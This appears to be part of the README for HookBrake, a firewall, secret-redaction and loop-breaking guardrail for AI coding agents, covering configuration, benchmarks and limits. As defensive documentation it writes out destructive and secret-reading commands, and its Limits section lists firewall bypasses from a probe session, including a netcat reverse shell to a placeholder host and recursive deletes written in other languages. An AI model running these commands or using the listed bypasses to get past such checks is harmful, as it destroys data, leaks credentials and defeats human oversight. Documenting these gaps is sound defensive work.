| Reasoning report | `hookbrake reasoning` | Reasoning tokens per session from local logs. Codex: the reported `reasoning_output_tokens`. Claude: an estimate from thinking-block characters / 4 | Measure only. Tested on synthetic logs built from the Codex schema, not real logs. Gemini not supported |
| Per-project report | `hookbrake report --by project` | Token use per working directory from local logs. Dollars only if you pass your own prices | Local only, no network. Synthetic fixtures |
| Protected paths | `protected_paths` | Folders the agent may never delete or overwrite: `rm`, `dd`, redirects, `mv`/`cp`, `sed -i`, `find -delete` and file-write tools are denied on them | Unit and interaction tests |
| Shape compaction | `compact_shapes` (off), `HOOKBRAKE_DISABLE=shapes` | Shrinks large JSON, diffs and aligned tables with one annotated elision line, each gated on the local token estimate | Unit tests only, on synthetic JSON, diffs and tables. No agent-level saving measured |
| Savings ledger | `hookbrake ledger` | Per-day and per-session report of characters trimmed, compactions, loops blocked, blocks and secrets redacted, from HookBrake's own counters. Money only when you pass `--price-per-mtok` | Local counters only; tokens inferred (characters / 4) |
| Unprefixed-secret warning | `secret_scan` | Warns about secrets with no known prefix (a secret-looking name with a random-looking value, or a long random token). **Warn only: does not redact** | 1 flag in non-fixture files of one 104-file repo; real-world false-positive rate not measured |

Compatibility: the original test suite passes unchanged with these features present, and `tests/test_new_features.py` runs them together (all on, each off alone, each made to crash in turn).

### Universal Command Wrapper (`hookbrake wrap`)

For agents or scripts without native `PreToolUse` / `PostToolUse` hooks (such as Codex pipelines or CI test runners), wrap any command directly:

```bash
hookbrake wrap -- pytest -q
```

HookBrake applies the firewall and git-aware loop breaker to the command line it is given before running it (not to what the wrapped program does internally), scrubs leaked secrets from stdout/stderr, and compacts passing noise while preserving failure tracebacks and saving the raw log to `~/.hookbrake/artifacts/`.

`hookbrake wrap --cmd-file <file>` reads the command from a file instead of argv (the handoff path for agent CLI hooks). The file is trusted input: its contents run with `bash -c` exactly like the positional command, with no sandboxing; an unreadable file fails with `Error: wrap: cannot read --cmd-file` (exit 1, no traceback), and a non-UTF-8 file fails with the decode error.

### Reading saved raw logs (`hookbrake artifact`)

Compaction markers include a pointer to the saved raw log. With the default `recovery_pointer = "path"` that pointer is the log's absolute path; set `recovery_pointer = "handle"` in `~/.hookbrake/config.toml` to print `recover: hookbrake artifact <id>` instead, so model-bound text carries no local usernames, directory layout or mount points. A project `hookbrake.toml` may only tighten this (`path` to `handle`), never loosen it - the same rule as the other settings.

`hookbrake artifact <id>` reads a saved log by its id (the 12 hex characters from the marker), resolved only inside the current `HOOKBRAKE_HOME`. Output is bounded by default: logs over 4,000 bytes print the first and last 2,000 bytes with an omitted-bytes notice; `--full` streams the whole log byte-exact; `--lines A:B` prints a line range, capped at 400 lines / 20,000 bytes.

Saved logs are mode 0600 (owner-only); with `redact_secrets` on (the default) they are stored after redaction, so redacted values are never recoverable. If a different file already exists at the computed id, or the filesystem does not support hard links, the marker says "full output could not be saved" and no artifact is written. Handle mode reduces what lands in model-bound text; it is not an access-control boundary - anyone with your local shell access can already read the artifacts directory.

## Configuration (`hookbrake.toml`)

Optional overrides in project root (`hookbrake.toml`) or `~/.hookbrake/config.toml`:

```toml
max_identical_retries = 3
max_unchanged_rereads = 3
max_ping_pong_cycles = 4
compact_threshold_chars = 2500
compact_min_input_chars = 0   # opt-in: outputs up to this many characters pass through unchanged (0 = off)
digest_min_chars = 10000      # below this, output passes through untouched: a digest there hides failure detail and
                              # the agent re-runs, which costs more than the tokens saved (0 = off)
profit_gate = false           # opt-in: decide per output whether compacting it is predicted to save, from the
                              # counted-run cost model, instead of the size threshold alone
profit_gate_run_tokens = 120000   # the run's total tokens, for the model's share-of-run estimate
profit_gate_calls_after = 1       # how many later calls re-read this output
profit_gate_min_saving_pct = 95   # predicted cost ratio a compaction has to reach to be worth it
compact_token_gate = true     # keep the original unless a local token estimate says the replacement is smaller
compact_shapes = false        # opt-in: also compact large JSON, diffs and aligned tables (each shape gated)
recovery_pointer = "path"     # or "handle": markers print 'recover: hookbrake artifact <id>' instead of the log path
redact_secrets = true
block_destructive_commands = true
block_exfiltration = true
check_test_tampering = true
strict_tests = false
strict_policy = false   # opt-in, see Modes below
```

**One escape hatch, and what it costs.** `allow_repo_policy_overrides = true` in your own `~/.hookbrake/config.toml` lets a project's `hookbrake.toml` loosen these settings as well as tighten them, including switching guards off. It is **off by default**, and leaving it off is the whole reason a cloned repository cannot neuter HookBrake by shipping a config file: with it off, a repo file that tries to loosen anything is ignored with a warning naming the file and the key, and the guard still runs. Turn it on only for a repository you wrote and control.

A `hookbrake.toml` in the project root can only tighten these settings (a lowered limit or a `true` switch); loosening values and `custom_block_patterns` are ignored with a warning unless your own `~/.hookbrake/config.toml` sets `allow_repo_policy_overrides = true`, and unknown keys are ignored with a warning. A missing config file is normal. A config that cannot be read, checked or parsed (access denied on the file or its directory, a symlink loop or dangling link, invalid TOML, or an invalid value for a known key) is not skipped and does not switch the guard off: it falls back to the built-in default rules, says so on stderr with the file and the key (`config-fallback`), and the command runs judged against those defaults. An invalid value for a known key is an error in `~/.hookbrake/config.toml` as well as in `hookbrake.toml`: for example `strict_tests = "true"` (a string, not a boolean) is rejected, not silently treated as off. Until the value is fixed or removed, every repo runs on the built-in defaults rather than your settings, and the warning names the key so it can be found. `PostToolUse` calls are not denied: they fall back to the built-in defaults so secrets are still redacted, with the config error on stderr, and your configured settings (for example `strict_policy`) are not applied while the config is broken. `hookbrake doctor`, `stats`, `audit` and `redact` also stop with a one-line error until it is fixed (the advisory MCP redact tool returns a `config_error` object instead). Unknown keys still only warn, and a missing config file is normal. On Python 3.10, if the optional [`tomli`](https://github.com/hukkin/tomli) package is installed (`python -m pip install tomli`; MIT licence; this is the code that became `tomllib` in 3.11), HookBrake uses it and reads full TOML. HookBrake does not require it and declares no dependency. Without it (no `tomllib` or `tomli`) a small built-in parser reads only simple TOML: `key = value` lines, `[sections]`, strings, integers, floats, booleans and single-line or multi-line arrays of strings (arrays of numbers are not supported). This is a change from earlier versions, which skipped an unreadable or malformed repo file with a warning; it now falls back to the defaults with a warning that names the file and the key. Valid TOML the Python 3.10 parser does not support (for example inline tables such as `x = { a = 1 }`, array-of-tables, multi-line strings, dates) is treated as an error there, in both `hookbrake.toml` and `~/.hookbrake/config.toml`, and falls back to the built-in defaults (in that repo for `hookbrake.toml`, in every repo for the global config), with a message naming the line and saying to simplify it or use Python 3.11+; it is not skipped. Python 3.11+ uses the standard `tomllib`. Tested on Linux as a non-root user only, and the 3.11+ path has not been run in this environment.

## Modes

Three tiers. Denied by default: the catastrophic (a recursive delete of `/` or your home, a force-push to a protected ref, sending a credential out, writing an agent or CI config). Warned by default and denied only under `strict_policy`: routine but destructive (uncommitted work, an environment dump, an infrastructure destroy, a `DROP`). Everything else is allowed.

| | Default | `strict_policy = true` |
| :--- | :--- | :--- |
| Loops, firewall, redaction of known key formats | On | On |
| `rm -rf` on `/`, `~`, wildcards and top-level system directories (`/usr`, `/etc`, ...) | Denied | Denied |
| Reads and copies of `.env`, SSH keys, `.npmrc`, `.kube/config` (a package's own `node_modules/**/.npmrc` is allowed) | Denied | Denied |
| Recursive `chmod`/`chown` on `/`, `~` or a top-level system directory | Denied | Denied |
| Identical read-only git inspection commands (`git status`, `log`, `diff`, ...) | The 20th identical call in a row is blocked | Same |
| `git reset --hard`, `git clean -fd`, `git checkout -- .`, `git restore .` | Warned, then run | Denied |
| `terraform`/`tofu`/`pulumi destroy`, `kubectl delete namespace`, SQL `DROP` | Warned, then run | Denied |
| `printenv`, `env`, `export -p` | Allowed | Denied |
| Generic `NAME=value` secrets (8+ characters unquoted, 8+ quoted), `mysql -pPASS`, `sshpass -p`, `--password VALUE`, `redis-cli -a`, `curl -u user:pass`, `docker login -p`, `aws configure set aws_secret_access_key`, `openssl -k` / `-pass pass:` | Not redacted | Redacted |
| `aws s3 rm --recursive`, `aws s3 rb --force`, `docker system prune`, `docker volume prune` | Allowed | Denied |

Passwords in `scheme://user:password@host` URLs are redacted for any scheme (case-insensitive, including JSON-escaped slashes and IPv6 hosts); a token-only user part (`https://TOKEN@host`) and a bare `user@host` are not, because they cannot be told apart from an ordinary user name, a `<` or `>` in the user name stops the match (`http://a<b:PASSWORD@host` is left as is), `host:port@host2` is read as user name and password (`http://example.com:8080@proxy.test` is masked, as clients parse it that way), and a password containing a raw `?`, `#`, `/`, backslash, quote or space is not matched at all (no partial masking). Redaction patterns cover the listed command forms only; unquoted passwords with spaces, `PASSWORD: some words` lines and other tools are not covered. Strict mode is pattern-based and can still be wrong: `git clean -n`, `git restore --staged` and `env | grep NAME` are allowed, but a SQL `DROP` mentioned inside `echo` is denied and environment dumps built through shell loops or other languages are not caught. A repository config can turn strict mode on but never off.

## Reproducible Benchmarks

These are one command's output before and after, on synthetic logs. It is a log-size result, not a session-token saving; the session-token and cost result is the measured line at the top of this page. Compaction is bounded: output over the threshold is cut to roughly the threshold, so it cannot keep unlimited detail. For pytest logs with failed assertions the output can be larger. The body, the failure detail, the footer and the hint are capped at the smaller of the raw log and twice the threshold, verified from a threshold of 1,200 up on four test logs with artifacts paths up to about 200 characters (between 1,000 and 1,200 it can be exceeded: observed overruns of up to about 150 characters with a long artifacts path in path mode, about 22 characters with a short path, and 3 characters in handle mode; below 1,000 the 200-character body floor, footer and hint can exceed it). **Two blocks ride outside that cap on purpose**: the complete list of failed test ids (up to 8,000 characters) and the decisive lines the fold would otherwise drop, because an id line costs tens of characters while the re-run it prevents costs a whole turn. A log with many failures can therefore be well over twice the threshold: measured at a 4,000-character threshold, a 62,922-character log with 90 failures digests to 18,568 characters (2.3x the cap, 118 FAILED lines kept), and at 2,500 it digests to 17,059 (3.4x). The total is still bounded: when the digest plus its decisive lines would reach 90% of the raw log, the whole log passes through untouched instead. It keeps the first 3 and last 8 lines and lines that look like failures or warnings (a fixed list of markers such as `error`, `FAILED`, `panic`, `Exception`, `npm ERR!`). When many tests fail it lists every failing test id in log order (shortened to the bare id if needed), and when even that does not fit it lists as many as fit from both ends and prints "N lines that look like failures; this block prints X of N" (or "all N are printed below" when nothing was left out). At the defaults, output under 10,000 characters (`digest_min_chars`) passes through unchanged and the command says so, so a small log is never silently mangled; `--threshold` compacts at any size. Measured at a 4,000-character threshold (`--threshold 4000`; the default is 2,500): with short pytest ids every failing test id and the "N failed" line are kept up to about 90 failures; with long ids (about 110 characters, with the assertion message) about 30; Go, unittest and jest ids were all kept up to 100 in the reviewer's sweep. Above that, ids are shortened to the bare test id and then listed as many as fit, with a count of how many this block prints out of how many there are. A single very long line keeps its start plus windows around its first, middle and last marker (or start, middle and end if it has no marker), so a cause that sits between those windows can still be lost. Lockfile diffs are collapsed by exact file name (`package-lock.json`, `yarn.lock`, ...). A second, weaker set of phrases (`no such file`, `unauthorized`, `forbidden`, `connection reset`, `certificate problem`, `quota exceeded`, `unhandled`, `oomkilled`, `out of memory`) is kept only when room is left after the failure lines, their context and the warnings, so these phrases can fill spare space but cannot push out a failure or a warning; checked on synthetic logs only (including floods of harmless lines containing those phrases), not on real logs. Anything else that matches no marker is dropped from the middle. When run by the hooks, `hookbrake wrap` or `compact --save-artifacts`, HookBrake saves the full raw log to `~/.hookbrake/artifacts/`.

Run `python benchmarks/run_benchmarks.py` from the repository root to reproduce these measurements on synthetic logs (first recorded by the author on `Python 3.14.7`, Windows; re-run on Linux with Python 3.10.12 with the same compaction ratios, 19/19, 0/5, 8/8, 4/4 and 100/100 process-concurrency results, but different latencies and a ten-thread stress count that Windows does not always meet - see the SQLite Concurrency line below):

| Workload (`threshold=4000`) | Original Chars | Compacted Chars | Reduction | Failure / Code Preserved? | Latency |
| :--- | ---: | ---: | ---: | :---: | ---: |
| `pytest` (300 tests, middle failure) | 14,106 | 260 | **-98.2%** | Yes | 0.74 ms |
| `go test -v` (150 tests, failure @ 55) | 18,397 | 350 | **-98.1%** | Yes | 0.10 ms |
| `jest` / `vitest` (200 tests + 19 suites) | 7,861 | 217 | **-97.2%** | Yes | 32.68 ms |
| Mixed `git diff` (4,000 lockfile + source lines) | 105,303 | 590 | **-99.4%** | Yes | 2.14 ms |

### Real project run: python-attrs test suite

One run of a public project's own tests, `python -m pytest -v -p no:cacheprovider tests` on python-attrs/attrs at commit af29c2a (Linux, Python 3.10.12, tiktoken `o200k_base`). The suite failed 3 tests in that environment for a real reason (the version string "dev1" breaks `int()` in `src/attr/_version_info.py`), nothing was injected. The failures depend on the checkout: a fresh full clone with tags on the same commit passed all tests (1416 passed, 15 skipped, 1 xfailed) and gave 38,390 tokens raw and 679 wrapped in one run. Both runs are in [docs/real-task-demo.md](https://github.com/appu2712/hookbrake/blob/main/docs/real-task-demo.md).

| | Chars | Lines | Tokens |
| :--- | ---: | ---: | ---: |
| Raw output | 138,559 | 1,582 | 39,651 |
| Through `hookbrake wrap` | 3,793 | 58 | 1,036 |

That is 97.4% fewer tool-output tokens for this command. It is not a saving on a whole AI session. All 3 failing test ids, all 3 `E ValueError ...` lines and the summary line (3 failed, 1413 passed) were kept, checked by exact line match against the raw log. 1,420 passing-test lines and the middle of each traceback's code context were cut (the output says how many lines were omitted), and the full raw log is saved on disk with its path printed in the footer. The loop breaker was also run on a command that always fails (a one-line Python script, not a test), with one session id: calls 1 and 2 ran, calls 3 and 4 were blocked, and the next call after a new file was added ran. The loop breaker shown there is included in HookBrake 0.3.1 and later. Steps to reproduce: [docs/real-task-demo.md](https://github.com/appu2712/hookbrake/blob/main/docs/real-task-demo.md). One project, one machine, one run, one tokenizer. That run used no AI agent. Separately, one Codex CLI pair on an artificial one-bug project fixed the bug in both runs (12,731 tokens plain, 4,603 with `hookbrake wrap`, "Tokens used" as printed by the CLI, one run each; the plain run already trimmed the noise itself), so it says nothing about quality or typical savings; details in the same document.


### Fact check through a web AI (one pair)

A synthetic pytest log (148 passed, 2 failed; 8,023 chars) was shortened to **1,367 chars (-83.0%)** at the default threshold. Exact-match check: the shortened output kept both failing test ids, both expected/actual value pairs, and both root-cause lines. Pasted into fresh web chats (ChatGPT free tier, Temporary chat, 2026-11-29), the model named both failing tests with the correct expected and actual values from the raw log and from the shortened output alike. One pair, fact extraction only: the model was not asked to fix code, and no AI coding session or total session tokens were measured. In a separate three-task paired pilot ([docs/real-task-demo.md](https://github.com/appu2712/hookbrake/blob/main/docs/real-task-demo.md)), agents fixed their bugs with and without HookBrake while wrapped runs used more CLI-reported tokens in all three pairs; output shortening is a log-size result, not a proven session-token saving.

* **Secret Redactor**: In the project's own test cases it caught **19/19** listed secret formats (AWS AKIA/ASIA/Secret, OpenAI, Anthropic, GitHub PAT, Slack webhook, SendGrid, npm, Docker PAT, Vercel, Supabase, Google OAuth, Stripe webhook, HuggingFace, JWT, DB URL passwords with `@`, Basic/Bearer auth) with **0/5** false positives on the sample prose and identifiers. Unlisted or unprefixed secret formats are not detected.
* **Firewall**: In the project's own test cases it blocked **8/8** bypass attempts (`bash -c "rm -rf /"`, PowerShell `Remove-Item`, flag-after-branch force-push, `+main`, `python -c open('.env')`, `<.env`, Windows backslash exfil) while allowing **4/4** safe commands (e.g. `--force-with-lease`, `feature/main-fix`, `.env.example`). These are example cases, not a guarantee against all bypasses.
* **SQLite Concurrency**: **100/100** calls recorded across 4 concurrent processes, each opening its own store per call (the way a hook uses it), and **500/500** barrier-synchronized calls across 10 threads sharing one store on Linux. The store has a lock budget - a 250 ms busy timeout and a 2.5 s retry deadline per call - because a held lock must not stall a tool call. On a slow Windows runner the ten-thread stress case can spend that budget: writes that miss it are **dropped, not delayed**, and the benchmark prints how many (`dropped past the budget=N`) instead of calling the run clean. Nothing is corrupted either way, and the per-call shape the hook uses recorded every write on every platform tested.

## Status, evidence and methodology

What is established and what is not, in 0.6.0. The probe session below was run on 0.5.3 (2026-11-28) and has not been re-run since; where a limit has been closed since then, [docs/audit/trust-readiness-register.md](https://github.com/appu2712/hookbrake/blob/main/docs/audit/trust-readiness-register.md) says which finding closed it and at which commit:

* **Retry control, secret redaction and the command firewall** are covered by unit tests and small offline fixtures. Under the default setting, retry control blocks a 3rd identical call when the 2 earlier runs failed or had an unknown result and the working tree did not change. None of this is measured on real agent sessions.
* **The retrieve store is local and unpruned.** Saved originals live in `~/.hookbrake/artifacts/` (mode 0600, named after the content hash) and nothing deletes them, so the directory grows with use; delete old files when you need the space, and any handle pointing at a deleted file stops working (`hookbrake retrieve` says so and exits 1). Handles resolve only inside that directory and never through a symbolic link. The saved text is what HookBrake received after redaction, not the original bytes of the tool's output.
* **The token gate is a heuristic, not a tokenizer.** It estimates tokens as the larger of characters / 4 and the number of word and punctuation runs. It is used only to compare a replacement against its own original, so a wrong absolute count does not change a decision; a replacement that is genuinely smaller but estimated as larger would be skipped (the original is kept, nothing is claimed). It does not measure what a provider bills.
* **Shape compaction is lossy and says how much.** A large JSON document keeps every key and the first 24 and last 4 items of a long list; a long diff keeps every changed line and the first and last 2 lines of each context run; a table keeps its first 12 and last 6 rows. Anything in between is replaced by a count, and the handle in the footer is the way back. A table block whose middle rows mention trouble is left alone, but a payload that hides its only important row inside an otherwise quiet table can still be cut, exactly as with the log path.
* **Output compaction is a bounded heuristic.** It cuts tool-output characters a lot on synthetic and one real-project log. It does not keep every line. See Limits.
* **The token and cost results are scoped to large outputs, on Codex.** The 13% fewer tokens and 23% cheaper on average, up to 26% and 41%, come from the five tasks whose largest tool output was 13,000 characters or more, paired against the same agent without HookBrake; every run behind them, and the intervals around the averages, are in [measured-results](https://github.com/appu2712/hookbrake/blob/main/docs/measured-results.md). They were measured on the development build of 6-8 December 2026. The current build's own batch, 28 paired Codex runs in December 2026 on 0.6.0 and on the build with the inline-code fix, found no saving (median ratio 1.004), and [measured-results](https://github.com/appu2712/hookbrake/blob/main/docs/measured-results.md) has it and says what it does not establish. On small outputs there is nothing to compact: the size floor passes output under 10,000 characters through untouched, on every path that compacts (`wrap`, the hooks and `hookbrake compact`). Two batches under that size did lose before the floor existed, at token ratios 1.232 and 1.336 (23% and 34% more tokens); both rows stay in measured-results.md and neither ran with the floor. Agent outcomes sit outside this claim: the runs recorded pass rates for both arms, and they are in the table.
* **A real agent session's tokens are mostly not tool output.** Each model call re-reads the whole conversation so far, and agent hosts truncate large tool outputs themselves, so output compaction alone can only move a small share of a session's tokens. Before claiming or testing session savings on a given workload, run `hookbrake ceiling` on a real session transcript: it replays the log, shows where the tokens actually went (fixed prompt and tool schemas, history re-reads, tool outputs, model replies), and computes the most output compression could have saved there, weighted by re-reads across later calls. `hookbrake stats` labels its compaction counter as an upper bound for the same reason, and separately reports an estimate of what blocked retry loops avoided.


### Methodology

* Synthetic benchmark logs were recorded by the author (Python 3.14.7, Windows) and re-run on Linux with Python 3.10.12 with the same compaction ratios and 19/19, 0/5, 8/8, 4/4 and 100/100 process-concurrency results, but different latencies.
* The python-attrs run pins the project at commit af29c2a and counts tokens with tiktoken `o200k_base`; retention is checked by exact line match against the raw log, and the full raw log is saved on disk. Both environments (3 failures; all pass) are documented in [docs/real-task-demo.md](https://github.com/appu2712/hookbrake/blob/main/docs/real-task-demo.md).
* The web fact-check pair used fresh Temporary chats on the ChatGPT free tier on 2026-11-29, one pair, fact extraction only.
* The paired-pilot negative control is the reference for agent-level outcomes: character reductions above are log-size results, not session-token savings.

## What this does not cover

Three named limits, in plain words, and nothing here is softened to make the rest read better:

- **A command sent to another machine is not judged.** `ssh host 'rm -rf /srv'` is checked as the ssh command it is, not as the command it runs there.
- **A path inside a container is invisible without `protected_paths`.** `docker exec web rm -rf /app` cannot be judged against the host's paths unless you name them.
- **Injection itself is not stopped.** The injection notice matches English phrasings plus one rule covering German, French, Spanish and Italian, and nothing else. It is a warning, not a filter, and a plainly worded attack will pass it.

## Limits

* HookBrake is a guardrail, not a sandbox. A hook only sees tool calls the agent routes through it. Real containment needs the tool's own sandbox, a container or a restricted account.
* Involuntary mode (`hookbrake shim run`) narrows the first half of that gap and does not close it: it covers a shell spawned by name, and the bypass list above says what it misses - an absolute interpreter path, a shebang, a container or another machine, a host that rebuilds PATH, and any program that execs its own interpreter.
* The firewall and redactor are pattern rules. Commands built through command substitution, `eval`, encoding or other tools (for example `find -delete`) can get past them.
* Threat model of the firewall: it catches common accidents by an agent that is trying to follow instructions, not a determined bypass. `docs/audit/firewall-coverage-matrix.md` reports the release corpus with false negatives and false positives counted apart, and `tools/coverage_matrix.py` re-runs it. Checked against this version with the default config, these were still allowed: `python3 -c "import shutil; shutil.rmtree('/home')"` (deleting from another language), `rsync -a --delete /empty/ /home/`, `find ~ -delete`, `shred -u .env`, `tar czf x.tgz .env` and `truncate -s 0 .env` (other tools touching `.env`), `Select-String -Path .env -Pattern KEY`, `sls KEY .env` and `findstr KEY .env` (PowerShell/Windows-native reads of `.env` that the read rules miss), `git push --mirror origin`, `git clean -fdx`, `gh api -X DELETE repos/OWNER/REPO/git/refs/heads/main`, `git push origin ":$BRANCH"` (ref built at run time), and `nc -e /bin/sh HOST 4444`. Direct forms such as `rm -rf /`, `sudo rm -rf /`, `rm -fr /`, `git push --force origin main`, `git -C repo push --force origin main`, `git push origin :main` and `git push --delete origin master` (deleting the remote main or master branch, also with `:refs/heads/...` or `-d`), and `cat .env` or `cp .env x` were denied. Known gaps in the main/master push rules, verified in this version: `git push --force-with-lease origin main` is allowed (the lease form is treated as safe on purpose, but it can still overwrite main), and force written as a refspec is allowed when the branch is not the bare name (`git push origin +HEAD:main`, `git push origin +refs/heads/main:refs/heads/main`); `git push origin +main` is denied. The rules also overblock: they match command text, so `echo 'git push --force origin main'` and `git commit -m '... git push --force origin main ...'` are denied, and so is `git push --force --dry-run origin main` or `-n`, which would not push anything. This list is a sample from one probe session on 2026-11-28, not a complete list of what gets through.
* Some routine but risky commands are warned about and then run by default, for example `git reset --hard`, `git clean -fd`, `terraform destroy` and `printenv`; the opt-in `strict_policy` setting denies them (see Modes). `rm -rf` on top-level system directories such as `/usr` or `/etc` is denied by default.
* The 10,000-character floor applies to every compaction path, including the structured shapes. A JSON document, diff or aligned table between about 2,500 and 10,000 characters therefore passes through untouched, exactly like any other output that size; the shapes only shrink output above the floor. `digest_min_chars = 0` restores compaction for smaller outputs.
* Commands over 32,768 characters are denied, including large heredocs, while command blocking is on. The cap is `max_checked_command_chars` in `~/.hookbrake/config.toml`: it can be raised up to 131,072 and not lowered below 32,768, and a repo config cannot change it. The checks scan the whole command, so the cap is a cost bound, not a safety bound. The scan is close to linear: measured with the default config on one Linux machine (`python tools/firewall_bench.py`, median of 25 runs), 1.0 ms at 200 characters, 12.9 ms at 5,000, 55.4 ms at 20,000 and 99.7 ms at 32,000, which is about 3 ms per 1,000 characters. That is the in-process decision only; a hook call also pays one interpreter start. A slower machine costs more: the same measurement on Windows with Python 3.14 reported about 7 ms per 1,000 characters, so expect roughly 3 to 7 ms per 1,000 depending on the machine, and run the script on yours before raising the cap. A command over the cap is denied before any rule runs, so it costs less than a scan.
* Unparseable hook input is not checked, and this is not a fail-closed security boundary for it. If hook stdin is empty or cannot be parsed (for example truncated JSON), `hookbrake hook` exits 0 with no output and no deny decision, and the checks do not run. In a synthetic test a complete `PreToolUse` payload for `rm -rf /` was denied (exit 2), while the same payload cut a few characters short gave exit 0 and empty output. The same happened when the JSON was valid but the command was not a string, for example `tool_input` given as a plain string or `command` given as a list: no command text is read, so the command rules have nothing to check (observed with synthetic payloads; whether any host sends such shapes was not verified). Invalid UTF-8 bytes inside an otherwise complete payload are replaced with U+FFFD and the payload is processed as usual. Unlike an unreadable or invalid config (see Configuration), the empty, unparseable and wrong-shape cases are not denied. What a host does after a hook exits 0 with no decision was not verified. Observed on Linux, Python 3.10; see `_handle_hook` in `src/hookbrake/cli.py`.
* Retry loop detection compares a fingerprint of the git working tree taken after each call with the one taken before the next. A command repeated 3 times with no change in between (default `max_identical_retries = 3`) is blocked when the earlier runs failed or their result is unknown (see the next bullet for exit-0 runs), and a command's own output (logs, junit or coverage reports, `__pycache__`, `*.pyc`, `.pytest_cache` and similar) does not count as a change. Any edit or new file between calls resets the count. Limits: changes to git-ignored files (installed dependencies, `.env`, `node_modules`) are not seen, so a loop that only changes those is still blocked as unchanged; in a non-git directory files over 256 KB are tracked by size and mtime only, so an edit that keeps both goes unseen, and in a git repo an edit to a tracked file that keeps both its size and its mtime can go unseen because git status itself may not report it (a same-size edit within the same timestamp, for example a script that rewrites a file instantly), so a loop whose only change is such an edit is still blocked, and a project over the caps gets no loop protection at all; outside a git repo a bounded file fingerprint is used instead (up to 5000 files, 20 MB of small-file content and about 1 second, skipping `.git`, `node_modules`, virtualenvs and generated caches), and when a cap is exceeded or `git status` fails or times out, the state is treated as unknown and the loop is not blocked. To clear a false block, change a tracked or untracked file, or run `hookbrake wrap` with a different `--session`.
* `hookbrake wrap` exit codes (tested on Linux only): the wrapped command's own code is passed through; 127 means the command was not found after every PATH directory could be searched, 126 means it exists but could not be started or that a PATH directory was not accessible so existence could not be checked, and a command killed by a signal exits 128 plus the signal number. On Windows the status value is passed through unchanged and not interpreted; that is not verified. An exit code of 2 from a wrapped command looks the same as a HookBrake block.
* Exit status and the loop breaker: only `hookbrake wrap` sees a command's exit status. A run that exits 0 ends the failure streak, so re-running a passing test, or polling a service, is not blocked at the 3rd call, and any identical streak in an unchanged tree stops at the 20th call (or at `max_identical_retries` when you set it higher). Native hooks do not provide a verified exit status, so a native-hook session keeps the 3-call limit for every command. The breaker trusts exit 0: a command that prints an error but exits 0 (`pytest || true`, a script that swallows a failure) counts as a success, and a command that exits 0 while changing something outside the working tree (a deploy, an API call, a database write) can repeat up to the 20-call cap. Outcomes are matched to the exact recorded call, so overlapping runs of the same command do not mix up results.
* Polling: identical read-only git inspection commands and a short list of read-only status commands (`gh run|pr|issue view|list|checks|status`, `kubectl get|describe`, `docker ps|images|compose ps`, with only listed flags) are blocked on the 20th identical call in a row. Add your own with `readonly_poll_commands` in the global config (ignored in repo config). Not measured on real sessions.
* The advisory MCP server (`hookbrake mcp`) only answers check, redact and retrieve requests; it does not enforce anything, and it has no session history, so it can never predict a retry-loop block. **It does not compact tool output and does not stop retry loops.** Those need `hookbrake wrap` (the path exercised in the pilot runs) or a hook adapter; a hook adapter can replace tool output only where the host tool's hook interface supports that, which is not confirmed in live sessions. An agent that has only the MCP server attached gets none of the output compaction or retry-block behaviour, so do not use it to measure token savings.
* Behaviour is pinned by the test suite and a synthetic behaviour matrix in `tests/`. The measured result on real tasks is the five-task comparison at the top of this page; the other runs behind it are offline fixtures and toy sessions, and no savings figure from those applies generally.
* The adapters follow each tool's documented hook format. Which ones have been run in a live session, and what that covered, is in [docs/support-matrix.md](https://github.com/appu2712/hookbrake/blob/main/docs/support-matrix.md). Hook behaviour can differ between tool versions (for example, hooks may not fire for subagent tool calls in some Claude Code versions).
* Failure detail in compaction is a heuristic. For pytest failures it keeps each failing source statement whole, the expected value, and the first and last lines of the nested actual report, within the size cap above. With 5 or more competing failures part of the nested actual output can still be cut (the output says so); with 4 or more distinct first error lines, failures that differ only in the failing statement can be hidden; grouping by first error line does not prove a shared root cause. The failing-file inventory reads only pytest-style `FAILED path::test` lines and counts distinct test ids per file; other formats get no inventory, and it never lists every id. Each failing call prints roughly twice as many tokens as the earlier, tighter version (about 1,650 against about 750 on one 9,489-character artifact), and whether the extra detail changes task results is not shown.
* Under `strict_policy` the generic secret rule also covers quoted key/value pairs such as `{"api_key": "..."}` or `{'password': '...'}` when the key name contains password, secret, token, api key, private key or access key and the value is 8 or more characters (a quoted value is redacted whole, including spaces, other punctuation, escaped quotes and real line breaks, when its closing quote is within 20,000 characters; if the closing quote is missing or farther away, everything after the opening quote to the end of the output is replaced, so a legitimate rest of the output can be lost; an unquoted value is redacted up to the next space, quote, comma, semicolon or closing bracket). A raw apostrophe inside a single-quoted value that is not escaped (`'abc'def'`) ends the value there, and the text after it is not redacted. One level of JSON escaped inside a JSON string (`{\"password\": \"...\"}`) is covered; two or more levels are not. It does not cover values in arrays, keys whose name has no such word, secrets split across tokens, or short values (under 8 characters), and it can redact a bare number under such a key. Default mode still redacts only the listed provider formats. This is pattern matching, not complete secret detection.
* Strict-mode assignment redaction runs in time linear in the text, and its cost depends on the text. In synthetic tests on one Linux development machine (200,000 characters, about 5 s per MB at worst, no promise for other hardware), text with a keyword (password, secret, token, ...) after long dotted or dashed name prefixes dropped from about 2.9 s to 0.14 s, while keyword-dense text such as repeated `PASSWORD ` ran about 2 to 5 times slower than before (0.16 s to 0.41 s) and pytest-like names were unchanged. This is a workload-dependent change, not a universal speedup. Matches were compared with the plain substitution on random and adversarial inputs and were identical.
* Secrets already in logs, prompts or git history are not removed.

---

## Project

Security policy: [SECURITY.md](https://github.com/appu2712/hookbrake/blob/main/SECURITY.md). Contributing: [CONTRIBUTING.md](https://github.com/appu2712/hookbrake/blob/main/CONTRIBUTING.md). MCP setup: [docs/mcp-setup.md](https://github.com/appu2712/hookbrake/blob/main/docs/mcp-setup.md).

## License

[MIT](https://github.com/appu2712/hookbrake/blob/main/LICENSE)
